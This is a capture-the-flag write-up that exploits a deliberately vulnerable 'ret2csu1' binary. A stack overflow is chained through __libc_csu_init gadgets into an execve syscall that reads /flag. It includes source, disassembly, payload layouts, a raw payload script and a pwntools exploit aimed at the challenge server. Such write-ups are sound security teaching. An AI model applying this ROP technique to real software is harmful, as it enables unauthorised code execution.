# ret2csu1 — Full Exploitation Writeup

**Category:** Pwn / Binary Exploitation
**Technique:** Stack Buffer Overflow → `ret2csu` → arbitrary `execve()`
**Arch:** x86-64, statically-known addresses (`no-pie`), no stack canary
**Goal:** Read `/flag` via a hijacked `execve("/bin/cat", ["/bin/cat","/flag",NULL], NULL)`
**Author:** Gantosay

---

## Table of Contents

1. [Challenge Source](#1-challenge-source)
2. [Binary Protections](#2-binary-protections)
3. [Static Analysis — Symbols & Global Data](#3-static-analysis--symbols--global-data)
4. [Disassembly Walkthrough](#4-disassembly-walkthrough)
   - 4.1 [`main()`](#41-main)
   - 4.2 [`ohMyBackdoor()`](#42-ohmybackdoor)
   - 4.3 [`__libc_csu_init()`](#43-__libc_csu_init)
5. [Finding the Bug](#5-finding-the-bug)
6. [Why a Normal ROP Chain Doesn't Work](#6-why-a-normal-rop-chain-doesnt-work)
7. [The `ret2csu` Technique](#7-the-ret2csu-technique)
8. [Building the Exploit, Step by Step](#8-building-the-exploit-step-by-step)
9. [Final Payload Layout](#9-final-payload-layout)
10. [Exploit Script](#10-exploit-script)
11. [Running It](#11-running-it)
12. [Why a Full Interactive Shell Is Much Harder Here](#12-why-a-full-interactive-shell-is-much-harder-here)
13. [All Commands Used During Analysis](#13-all-commands-used-during-analysis)
14. [References](#14-references)

---

## 1. Challenge Source

The challenge ships the source used to build the binary. It is reproduced below with
added inline commentary explaining the *intent* behind every piece — this is the most
useful part to read before looking at the disassembly, because it tells you exactly
what the author hid and why.

```c
// gcc ret2csu1.c -fno-stack-protector -no-pie -o pwn -g -masm=intel
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <sys/syscall.h>

void init();
void ohMyBackdoor(__int64_t a, __int64_t b, __int64_t c);

// ---- Two banner strings, printed with raw `write` syscalls ----
char *hello1 = "Which one you like more,write or puts?\n";
char *hello2 = "I hide some useful text in this elf.Remember to check it!\n";

// ---- THE GIFTS -------------------------------------------------
// gift1: a ready-made pointer to "/bin/cat" sitting in .data.
//        Its address is small (fits in 32 bits) — this matters a lot later.
char *gift1 = "/bin/cat";

// gift2: a ready-made, NULL-terminated argv[] array for `cat /flag`.
//        This is the actual "gift" that solves the challenge: the author
//        pre-built exactly the argv you need to leak the flag.
char *gift2[] = {"/bin/cat", "/flag", NULL};

// gift3: NOT a string — it's a *code pointer*. It stores the address of
//        ohMyBackdoor()+0x40, which (as we'll see in the disassembly) is
//        the exact byte offset of the two instructions:
//            mov rax, 59   ; SYS_execve
//            syscall
//        i.e. it lets you reach the raw execve syscall WITHOUT passing
//        the magic-number check in ohMyBackdoor(). This is the second,
//        more subtle gift.
size_t gift3 = (size_t)ohMyBackdoor + 0x40;

void init()
{
    // Unbuffered I/O so our writes/reads aren't held up in libc buffers.
    setvbuf(stderr, 0, 2, 0);
    setvbuf(stdout, 0, 2, 0);
    setvbuf(stdin, 0, 2, 0);
}

// A "backdoor" that LOOKS like the intended way in, but is actually a
// red herring / distraction: reaching it normally requires you to put
// three specific 64-bit magic numbers in rdi/rsi/rdx. If they match,
// it raw-syscalls execve(a, b, c) with whatever rdi/rsi/rdx already are
// (the three parameters). Since a/b/c ARE the magic numbers themselves
// (not valid pointers), calling this function "the intended way" and
// passing the check would make execve() dereference garbage and crash.
// The *real* trick is to jump straight past the `cmp` checks directly
// into the "mov rax,59; syscall" bytes — which is exactly what `gift3`
// points to.
void ohMyBackdoor(__int64_t a, __int64_t b, __int64_t c)
{
    // syscall(SYS_execve,a,b,c);
    if (a == 0x46616c6c77316e64 && b == 0x57616e7473414749 && c == 0x726c667269656e64)
    {
        __asm__(
            "mov rax,59;"
            "syscall;"
        );
    }
}

int main()
{
    init();
    char message[0x20];          // <-- 32-byte stack buffer
    __asm__(
        // write(1, hello1, 40)
        "mov rdi,1;"
        "mov rsi,[hello1];"
        "mov rdx,40;"
        "mov rax,1;"
        "syscall;"
        // write(1, hello2, 59)
        "mov rdi,1;"
        "mov rsi,[hello2];"
        "mov rdx,59;"
        "mov rax,1;"
        "syscall;"
        // read(0, message, 0x70)   <-- 0x70 = 112 bytes into a 32-byte buffer!
        "xor rdi,rdi;"
        "lea rsi,[rbp-0x20];"
        "mov rdx,0x70;"
        "mov rax,0;"
        "syscall;"
    );
}
```

**The bug in one sentence:** `main()` allocates a 32-byte (`0x20`) local buffer but
reads up to 112 bytes (`0x70`) into it with a raw `read` syscall — a classic stack
buffer overflow, with no canary and no PIE to get in the way.

---

## 2. Binary Protections

```
$ file pwn
pwn: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, ... with debug_info, not stripped

$ checksec ./pwn     # (via pwntools)
Arch:       amd64-64-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
```

What this means for us:

| Protection | Status | Impact |
|---|---|---|
| Stack canary | **Off** | We can overwrite the return address directly, no canary to guess/leak. |
| PIE | **Off** | Every address in `.text`/`.data` (functions, globals, gadgets) is a fixed, known constant — no leak needed for those. |
| NX | **On** | We cannot execute shellcode on the stack — we must reuse existing code (ROP / `ret2csu` / `ret2syscall`). |
| RELRO | Partial | GOT itself is protected after relocation, but ordinary `.data` globals (`gift1`, `gift2`, `gift3`, `hello1`, `hello2`) remain writable — not needed for this exploit, but relevant if you explore further. |

No PIE + no canary + NX is the classic signature of a **return-oriented-programming**
challenge: you can't inject code, but you *can* hijack control flow and reuse
existing, fixed-address code.

---

## 3. Static Analysis — Symbols & Global Data

```
$ readelf -s pwn | egrep "ohMyBackdoor|main|init$|__libc_csu_init|hello1|hello2|gift1|gift2|gift3"

    62: 00000000004005a7    97 FUNC    GLOBAL DEFAULT   13 init
    63: 00000000004006d0   101 FUNC    GLOBAL DEFAULT   13 __libc_csu_init
    68: 0000000000400654   110 FUNC    GLOBAL DEFAULT   13 main
    74: 0000000000400608    76 FUNC    GLOBAL DEFAULT   13 ohMyBackdoor
    72: 0000000000601030     8 OBJECT  GLOBAL DEFAULT   23 hello1
    58: 0000000000601038     8 OBJECT  GLOBAL DEFAULT   23 hello2
    54: 0000000000601040     8 OBJECT  GLOBAL DEFAULT   23 gift1
    71: 0000000000601050    24 OBJECT  GLOBAL DEFAULT   23 gift2
    57: 0000000000601068     8 OBJECT  GLOBAL DEFAULT   23 gift3
```

Dumping the raw bytes of `.data` confirms exactly what each pointer holds:

```
$ readelf -x .data pwn
Hex dump of section '.data':
  0x00601030 58074000 00000000 80074000 00000000   hello1=0x400758, hello2=0x400780
  0x00601040 bb074000 00000000 00000000 00000000   gift1=0x4007bb,  (padding)
  0x00601050 bb074000 00000000 c4074000 00000000   gift2[0]=0x4007bb, gift2[1]=0x4007c4
  0x00601060 00000000 00000000 48064000 00000000   gift2[2]=NULL,     gift3=0x400648
```

So, concretely:

| Symbol | Address | Value | Meaning |
|---|---|---|---|
| `gift1` | `0x601040` | `0x4007bb` | pointer to the string `"/bin/cat"` |
| `gift2` | `0x601050` | `{0x4007bb, 0x4007c4, 0}` | a ready-made `argv[]`: `{"/bin/cat", "/flag", NULL}` |
| `gift3` | `0x601068` | `0x400648` | a code pointer into the middle of `ohMyBackdoor` |

`0x400648` is the address we need to understand next — it's inside `ohMyBackdoor`.

---

## 4. Disassembly Walkthrough

All addresses below come straight from `objdump -M intel -d pwn`.

### 4.1 `main()`

```asm
0000000000400654 <main>:
  400654: 55                      push   rbp
  400655: 48 89 e5                mov    rbp, rsp
  400658: 48 83 ec 20             sub    rsp, 0x20        ; <- "message" buffer = [rbp-0x20 .. rbp-0x1]
  40065c: b8 00 00 00 00          mov    eax, 0x0
  400661: e8 41 ff ff ff          call   4005a7 <init>

  ; write(1, hello1, 0x28)
  400666: 48 c7 c7 01 00 00 00    mov    rdi, 0x1
  40066d: 48 8b 34 25 30 10 60 00 mov    rsi, QWORD PTR ds:0x601030   ; rsi = hello1's VALUE
  400675: 48 c7 c2 28 00 00 00    mov    rdx, 0x28
  40067c: 48 c7 c0 01 00 00 00    mov    rax, 0x1
  400683: 0f 05                   syscall

  ; write(1, hello2, 0x3b)
  400685: 48 c7 c7 01 00 00 00    mov    rdi, 0x1
  40068c: 48 8b 34 25 38 10 60 00 mov    rsi, QWORD PTR ds:0x601038
  400694: 48 c7 c2 3b 00 00 00    mov    rdx, 0x3b
  40069b: 48 c7 c0 01 00 00 00    mov    rax, 0x1
  4006a2: 0f 05                   syscall

  ; read(0, &message, 0x70)   <-- THE BUG
  4006a4: 48 31 ff                xor    rdi, rdi
  4006a7: 48 8d 75 e0             lea    rsi, [rbp-0x20]   ; rsi = &message  (exactly rbp-0x20)
  4006ab: 48 c7 c2 70 00 00 00    mov    rdx, 0x70         ; <-- 112 bytes requested!
  4006b2: 48 c7 c0 00 00 00 00    mov    rax, 0x0
  4006b9: 0f 05                   syscall

  4006bb: b8 00 00 00 00          mov    eax, 0x0
  4006c0: c9                      leave
  4006c1: c3                      ret
```

**Key fact for the exploit:** `message` lives at `rbp-0x20`. The prologue is a
textbook `push rbp; mov rbp, rsp; sub rsp, 0x20`, so the memory layout from the
start of `message` upward is:

```
rbp-0x20  ┌────────────────────────────┐  <- message[0]   (start of our input)
          │   32 bytes (message[])     │
rbp-0x00  ├────────────────────────────┤  <- saved RBP (8 bytes)
rbp+0x08  ├────────────────────────────┤  <- return address (8 bytes)  <-- overwrite THIS
          └────────────────────────────┘
```

Distance from the start of the buffer to the return address =
`0x20 (buffer) + 0x08 (saved rbp) = 0x28 = 40 bytes`.

Since the `read()` allows up to `0x70 = 112` bytes and we only need `40` bytes of
padding plus `64` more bytes of ROP data (`= 104` total, see §9), **everything fits
inside the single allowed read** — no need for a second-stage read.

### 4.2 `ohMyBackdoor()`

```asm
0000000000400608 <ohMyBackdoor>:
  400608: 55                      push   rbp
  400609: 48 89 e5                mov    rbp, rsp
  40060c: 48 89 7d f8             mov    QWORD PTR [rbp-0x8], rdi   ; save a
  400610: 48 89 75 f0             mov    QWORD PTR [rbp-0x10], rsi  ; save b
  400614: 48 89 55 e8             mov    QWORD PTR [rbp-0x18], rdx  ; save c

  400618: 48 b8 64 6e 31 77 6c 6c 61 46   movabs rax, 0x46616c6c77316e64
  400622: 48 39 45 f8             cmp    QWORD PTR [rbp-0x8], rax
  400626: 75 29                   jne    400651                     ; mismatch -> skip syscall

  400628: 48 b8 49 47 41 73 74 6e 61 57   movabs rax, 0x57616e7473414749
  400632: 48 39 45 f0             cmp    QWORD PTR [rbp-0x10], rax
  400636: 75 19                   jne    400651

  400638: 48 b8 64 6e 65 69 72 66 6c 72   movabs rax, 0x726c667269656e64
  400642: 48 39 45 e8             cmp    QWORD PTR [rbp-0x18], rax
  400646: 75 09                   jne    400651

  400648: 48 c7 c0 3b 00 00 00    mov    rax, 0x3b        ; <-- SYS_execve = 59.  **THIS IS gift3!**
  40064f: 0f 05                   syscall                 ; <-- raw syscall, uses CURRENT rdi/rsi/rdx

  400651: 90                      nop
  400652: 5d                      pop    rbp
  400653: c3                      ret
```

Two important observations:

1. `0x400608 + 0x40 = 0x400648` — exactly the `mov rax,0x3b` instruction. **That's
   what `gift3` points to.** If we jump directly to `0x400648` we skip all three
   magic-number comparisons entirely and go straight to `mov rax,59; syscall`.
2. This raw `syscall` instruction does **not** set `rdi`/`rsi`/`rdx` itself — it uses
   whatever is already in those registers at the moment of the jump. So whoever
   controls `rdi`/`rsi`/`rdx` *before* landing here fully controls the arguments to
   `execve()`.

Put together: **jumping to `gift3` (`0x400648`) with `rdi`/`rsi`/`rdx` set to valid
`execve()` arguments gives us an unrestricted, un-gated `execve()` call.**

### 4.3 `__libc_csu_init()`

Since the binary never calls `read()`/`write()` through a function pointer we can
simply "pop" (there's no `pop rdi; ret` gadget anywhere — the program only uses raw
inline assembly for syscalls, so libc's usual gadgets aren't linked in the way a
normal binary would expose them), we need another way to control three registers.
The standard answer for this situation is `__libc_csu_init`, a function that's part
of glibc's ELF-constructor plumbing and is *always* present, even in a mostly
syscall-only binary like this one, because the compiler emits it unconditionally
for the `.init_array` walk.

```asm
00000000004006d0 <__libc_csu_init>:
  4006d0: 41 57                   push   r15
  4006d2: 41 56                   push   r14
  4006d4: 49 89 d7                mov    r15, rdx
  4006d7: 41 55                   push   r13
  4006d9: 41 54                   push   r12
  4006db: 4c 8d 25 2e 07 20 00    lea    r12, [rip+0x20072e]      ; &__frame_dummy_init_array_entry
  4006e2: 55                      push   rbp
  4006e3: 48 8d 2d 2e 07 20 00    lea    rbp, [rip+0x20072e]      ; &__do_global_dtors_aux_fini_array_entry
  4006ea: 53                      push   rbx
  4006eb: 41 89 fd                mov    r13d, edi
  4006ee: 49 89 f6                mov    r14, rsi
  4006f1: 4c 29 e5                sub    rbp, r12
  4006f4: 48 83 ec 08             sub    rsp, 0x8
  4006f8: 48 c1 fd 03             sar    rbp, 0x3
  4006fc: e8 87 fd ff ff          call   400488 <_init>
  400701: 48 85 ed                test   rbp, rbp
  400704: 74 20                   je     400726
  400706: 31 db                   xor    ebx, ebx
  400708: 0f 1f 84 00 00 00 00 00 nop
                                                              ; ---- GADGET #1 ("the setter") ----
  400710: 4c 89 fa                mov    rdx, r15           ; rdx = r15
  400713: 4c 89 f6                mov    rsi, r14           ; rsi = r14   (full 64-bit!)
  400716: 44 89 ef                mov    edi, r13d          ; rdi = r13d  (only LOWER 32 BITS!)
  400719: 41 ff 14 dc             call   QWORD PTR [r12+rbx*8]   ; call *(r12 + rbx*8)
  40071d: 48 83 c3 01             add    rbx, 0x1
  400721: 48 39 dd                cmp    rbp, rbx
  400724: 75 ea                   jne    400710
                                                              ; ---- GADGET #2 ("the popper") ----
  400726: 48 83 c4 08             add    rsp, 0x8
  40072a: 5b                      pop    rbx
  40072b: 5d                      pop    rbp
  40072c: 41 5c                   pop    r12
  40072e: 41 5d                   pop    r13
  400730: 41 5e                   pop    r14
  400732: 41 5f                   pop    r15
  400734: c3                      ret
```

Two reusable gadgets fall out of this function (the classic **`ret2csu`** technique,
first published by Hitcon/HCTF folks and documented at
<https://i.blackhat.com/briefings/asia/2018/asia-18-Marco-return-to-csu-a-new-method-to-bypass-the-64-bit-Linux-ASLR-wp.pdf>):

- **Gadget 2** — `0x40072a`: `pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret`
  Lets us load **six** registers straight off the stack with a single `ret`.
- **Gadget 1** — `0x400710`: `mov rdx, r15; mov rsi, r14; mov edi, r13d; call [r12+rbx*8]`
  Copies `r15 → rdx`, `r14 → rsi`, `r13 (low 32 bits) → rdi`, then calls whatever
  function pointer lives at `*(r12 + rbx*8)`.

Chaining gadget 2 → gadget 1 gives full control over `rdx`, `rsi`, (32 bits of)
`rdi`, and an arbitrary **call** target — which is exactly the primitive needed to
invoke `execve()` through `gift3`.

> **Important caveat (bookkeeping for later):** the instruction that sets `rdi` is
> `mov edi, r13d` — a **32-bit** move. It zero-extends into `rdi`, discarding
> anything a 64-bit stack/heap address would carry in its upper bits. That's fine
> here because our target string `"/bin/cat"` lives at the small, fixed address
> `0x4007bb` (well under 4 GB), but it is the reason a *real* interactive shell is
> much harder on this binary (see §12).

---

## 5. Finding the Bug

The bug is a single, glaring mismatch between the buffer size and the read length,
both visible directly in `main`'s disassembly:

```
sub    rsp, 0x20          ; allocates a 32-byte buffer
...
lea    rsi, [rbp-0x20]    ; read target = start of that same buffer
mov    rdx, 0x70          ; but asks to read 112 bytes!
```

`112 - 32 = 80` bytes of overflow room, more than enough to overwrite the saved
`rbp` (8 bytes) and the return address (8 bytes) and then keep writing a full ROP
chain onto the stack above the return address. There's no stack canary to detect
the corruption and no PIE to stop us from hard-coding gadget addresses.

---

## 6. Why a Normal ROP Chain Doesn't Work

A "normal" 64-bit ROP chain to call `execve(path, argv, envp)` would look for three
gadgets: `pop rdi; ret`, `pop rsi; ret`, `pop rdx; ret`, then a `ret` into the
`execve` syscall wrapper. Searching the binary (`objdump -d` + manual inspection, or
a gadget scanner such as ROPgadget/ropper) turns up **none of these** — the program
only uses raw inline-assembly syscalls, so no libc wrapper functions (and hence no
of their usual surrounding gadgets) are referenced anywhere in `.text`. The only
non-trivial, "generic" code that's *guaranteed* to exist in a dynamically linked
binary regardless of what the author wrote is `__libc_csu_init` — which is exactly
why `ret2csu` is the intended technique here.

---

## 7. The `ret2csu` Technique

Summarizing §4.3 in exploit terms: by placing the following on the stack (in order)
and redirecting `main`'s return address to **Gadget 2** (`0x40072a`), we can:

1. **Gadget 2** pops 6 attacker-controlled values into `rbx, rbp, r12, r13, r14, r15`.
2. Its trailing `ret` jumps to whatever address we supplied last — we point it at
   **Gadget 1** (`0x400710`).
3. **Gadget 1** copies `r15→rdx`, `r14→rsi`, `r13→rdi` (32-bit), then
   `call [r12 + rbx*8]`.

If we set `rbx = 0`, then `call [r12 + 0*8]` is just `call [r12]` — a call through
whatever pointer sits at address `r12`. So all we need is a *memory location* that
already contains the address we actually want to call. That's precisely what
`gift3` is for:

```
gift3 (0x601068)  -->  contains the value 0x400648
```

So: `r12 = 0x601068` ⇒ `call [0x601068]` ⇒ `call 0x400648` ⇒ lands directly on
`mov rax, 0x3b; syscall` inside `ohMyBackdoor`, **bypassing the magic-number check
completely**, with `rdi/rsi/rdx` already set to whatever we want by steps 1–3 above.

Since a *successful* `execve()` replaces the entire process image, it never returns
— so we don't need to worry about what Gadget 1's `call` instruction does on return
(normally it would come back and loop/increment `rbx`), making this a clean,
one-shot chain.

---

## 8. Building the Exploit, Step by Step

**Goal:** `execve("/bin/cat", ["/bin/cat", "/flag", NULL], NULL)`

We need:

| Register | Target value | Where it comes from |
|---|---|---|
| `rdi` | pointer to `"/bin/cat"` | `gift1`'s **value**, `0x4007bb` |
| `rsi` | pointer to the `argv[]` array | the **address** of `gift2`, `0x601050` |
| `rdx` | pointer to the `envp[]` array, or `NULL` | `0` (the kernel accepts a `NULL` envp) |
| call target | `0x400648` ("mov rax,59; syscall") | via `gift3` at `0x601068` |

Mapping onto the `ret2csu` registers (remember gadget 1 does `rdx=r15, rsi=r14,
rdi=r13d`):

```
r13 = 0x4007bb     (-> rdi)
r14 = 0x601050     (-> rsi)
r15 = 0            (-> rdx)
r12 = 0x601068     (&gift3, used as the call target's base pointer)
rbx = 0            (so call [r12 + rbx*8] == call [r12])
rbp = 1            (irrelevant — the loop body never gets a chance to re-check it,
                     since execve() never returns)
```

### 8.1 Trying it and confirming it manually (no pwntools, local)

Before writing the "real" exploit I verified the whole chain with a minimal,
dependency-free Python script and fed it straight into the binary:

```bash
$ python3 -c "
import struct
p = b'A'*40
p += struct.pack('<Q', 0x40072a)     # Gadget 2
p += struct.pack('<Q', 0)            # rbx
p += struct.pack('<Q', 1)            # rbp
p += struct.pack('<Q', 0x601068)     # r12 -> &gift3
p += struct.pack('<Q', 0x4007bb)     # r13 -> rdi = \"/bin/cat\"
p += struct.pack('<Q', 0x601050)     # r14 -> rsi = argv = gift2
p += struct.pack('<Q', 0)            # r15 -> rdx = NULL
p += struct.pack('<Q', 0x400710)     # Gadget 1
open('payload.bin','wb').write(p)
"
$ (cat payload.bin; sleep 0.2) | ./pwn
Which one you like more,write or puts?
I hide some useful text in this elf.Remember to check it!
/bin/cat: /flag: No such file or directory
```

The error message is actually the proof the exploit worked: `/bin/cat` really did
get `execve`'d with `argv = ["/bin/cat", "/flag", NULL]` — it just couldn't find
`/flag` on my local test machine. On the real remote server, where `/flag` exists,
this prints the flag's contents directly to stdout.

---

## 9. Final Payload Layout

Total length: **104 bytes** (well under the 112-byte limit of the vulnerable `read`).

```
Offset   Size  Content                          Purpose
------   ----  -------------------------------  ----------------------------------------
0x00     40    b'A' * 40                        Fill message[0x20] + saved RBP (don't care)
0x28      8    0x000000000040072a               Overwrite return address -> Gadget 2 (pop chain)
0x30      8    0x0000000000000000               rbx = 0
0x38      8    0x0000000000000001               rbp = 1   (unused)
0x40      8    0x0000000000601068               r12 = &gift3
0x48      8    0x00000000004007bb               r13 = ptr to "/bin/cat"   -> becomes rdi
0x50      8    0x0000000000601050               r14 = &gift2 (argv[])    -> becomes rsi
0x58      8    0x0000000000000000               r15 = 0 (envp = NULL)    -> becomes rdx
0x60      8    0x0000000000400710               Gadget 2's trailing ret -> Gadget 1 (the caller)
```

Execution trace once the payload is sent:

```
main()'s "ret"  ──────────────▶  0x40072a  (Gadget 2)
  pop rbx   = 0
  pop rbp   = 1
  pop r12   = 0x601068
  pop r13   = 0x4007bb
  pop r14   = 0x601050
  pop r15   = 0
  ret       ───────────────────▶ 0x400710  (Gadget 1)
      mov rdx, r15        ; rdx = 0
      mov rsi, r14        ; rsi = 0x601050   (&gift2)
      mov edi, r13d       ; rdi = 0x4007bb   ("/bin/cat")
      call [r12 + rbx*8]  ; call [0x601068]  == call 0x400648
          ──────────────────▶ 0x400648  (inside ohMyBackdoor, == gift3)
              mov rax, 0x3b   ; SYS_execve
              syscall         ; execve("/bin/cat", gift2, NULL)  --> process replaced, flag printed
```

---

## 10. Exploit Script

```python
#!/usr/bin/env python3
from pwn import *
import sys

context.binary = elf = ELF('./pwn')
context.log_level = 'info'

# ---- remote target ----
HOST = "bee33ac5e95521df835c19c3.tcp-ctf2.dasctf.com"
PORT = 9999

if len(sys.argv) > 1 and sys.argv[1].upper() == "REMOTE":
    # ssl=True + sni (default True, uses HOST) replicates:
    #   ncat --ssl --ssl-servername HOST HOST PORT
    io = remote(HOST, PORT, ssl=True, sni=HOST)
else:
    io = process('./pwn')

csu_pop  = 0x40072a   # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
csu_call = 0x400710   # mov rdx,r15; mov rsi,r14; mov edi,r13d; call [r12+rbx*8]

gift3_addr = elf.symbols['gift3']   # &gift3  -> ohMyBackdoor+0x40 ("mov rax,59; syscall")
gift2_addr = elf.symbols['gift2']   # &gift2  -> {"/bin/cat","/flag",NULL}
bincat_ptr = 0x4007bb                # value of gift1: pointer to "/bin/cat"

payload  = b'A' * 40                 # fill buffer (0x20) + saved rbp (0x8)
payload += p64(csu_pop)
payload += p64(0)                    # rbx = 0
payload += p64(1)                    # rbp = 1 (unused)
payload += p64(gift3_addr)           # r12 -> &gift3
payload += p64(bincat_ptr)           # r13 -> rdi = "/bin/cat"
payload += p64(gift2_addr)           # r14 -> rsi = argv = gift2
payload += p64(0)                    # r15 -> rdx = envp = NULL
payload += p64(csu_call)             # execve("/bin/cat", gift2, NULL)

io.recvuntil(b'puts?\n')
io.recvuntil(b'it!\n')
io.send(payload)

io.interactive()
```

Usage:

```bash
python3 exploit.py            # local test  (spawns ./pwn directly)
python3 exploit.py REMOTE     # remote test (TLS connection to the CTF server)
```

---

## 11. Running It

**Local:**

```
$ python3 exploit.py
[*] '/path/to/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
[+] Starting local process './pwn'
[*] Switching to interactive mode
Which one you like more,write or puts?
I hide some useful text in this elf.Remember to check it!
/bin/cat: /flag: No such file or directory
```

(`/flag` doesn't exist on a local dev machine — that's expected.)

**Remote:**

```
$ python3 exploit.py REMOTE
[+] Opening connection to bee33ac5e95521df835c19c3.tcp-ctf2.dasctf.com on port 9999: Done
[*] Switching to interactive mode
Which one you like more,write or puts?
I hide some useful text in this elf.Remember to check it!
flag{...}
```

---

## 12. Why a Full Interactive Shell Is Much Harder Here

It's tempting to try to go further and pop an interactive `/bin/sh` instead of just
reading the flag. Two things specifically block this on this binary:

1. **No `"/bin/sh"` string exists anywhere in the binary.** Only `"/bin/cat"` and
   `"/flag"` are present as hard-coded, fixed-address strings. To spawn a shell you
   would need to *write* such a string into memory yourself (e.g. onto the stack).

2. **`ret2csu`'s register-setting gadget truncates `rdi` to 32 bits**
   (`mov edi, r13d`). A string you place on the stack lives at a large,
   roughly-48-bit address (e.g. `0x7ffc...`) — far larger than 32 bits — so it
   cannot be passed through this particular gadget as the `execve()` path
   argument without being silently truncated to garbage, which causes `execve`
   to fail (`EFAULT`) and the program to crash.

The standard fix is a **`ret2libc`** attack: leak a libc pointer (e.g. via the
resolved GOT entry of `setvbuf`, which is called once in `init()`), compute the
libc base from it, then use a genuine `pop rdi; ret` gadget *from libc itself*
(which uses a full 64-bit `pop`, with no truncation) to point `rdi` at libc's own
internal `"/bin/sh"` string, and finally call `system()`/`execve()`. That approach
needs the exact `libc.so` used by the remote server (to compute correct offsets),
which wasn't provided with this challenge — so this writeup stops at the flag-read
primitive, which is the intended solution for this particular binary (note how the
author deliberately provided `gift2 = {"/bin/cat","/flag",NULL}` instead of a
`"/bin/sh"` string — that's a strong signal the intended solve is exactly what
we did).

---

## 13. All Commands Used During Analysis

```bash
# Identify the file type / sanity-check it's executable
file pwn
chmod +x pwn

# Confirm protections (manually, without pwntools)
readelf -h pwn | grep -i type                 # EXEC vs DYN -> PIE on/off
readelf -l pwn | grep -i GNU_STACK -A1        # RWE flags on the stack segment (NX check)

# List the symbols / addresses we need
readelf -s pwn | egrep "ohMyBackdoor|main|init$|__libc_csu_init|__libc_csu_fini|hello1|hello2|gift1|gift2|gift3"

# Dump the raw .data section to read gift1/gift2/gift3's actual values
readelf -x .data pwn

# Disassemble the three functions that matter, in Intel syntax
objdump -M intel -d pwn --disassemble=main
objdump -M intel -d pwn --disassemble=ohMyBackdoor
objdump -M intel -d pwn --disassemble=__libc_csu_init

# Build + fire a minimal raw payload locally (no pwntools) to validate the chain
python3 -c "
import struct
p = b'A'*40
p += struct.pack('<Q', 0x40072a)
p += struct.pack('<Q', 0)
p += struct.pack('<Q', 1)
p += struct.pack('<Q', 0x601068)
p += struct.pack('<Q', 0x4007bb)
p += struct.pack('<Q', 0x601050)
p += struct.pack('<Q', 0)
p += struct.pack('<Q', 0x400710)
open('payload.bin','wb').write(p)
"
(cat payload.bin; sleep 0.2) | ./pwn

# Final exploit (local and remote)
python3 exploit.py
python3 exploit.py REMOTE
```

---

## 14. References

- Marco Oliverio et al., *"Return to CSU: A New Method to Bypass 64-bit Linux
  ASLR"* — BlackHat Asia 2018.
  <https://i.blackhat.com/briefings/asia/2018/asia-18-Marco-return-to-csu-a-new-method-to-bypass-the-64-bit-Linux-ASLR-wp.pdf>
- `pwntools` documentation — <https://docs.pwntools.com/>
- x86-64 System V ABI calling convention (register order for syscalls/functions):
  `rdi, rsi, rdx, r10, r8, r9`
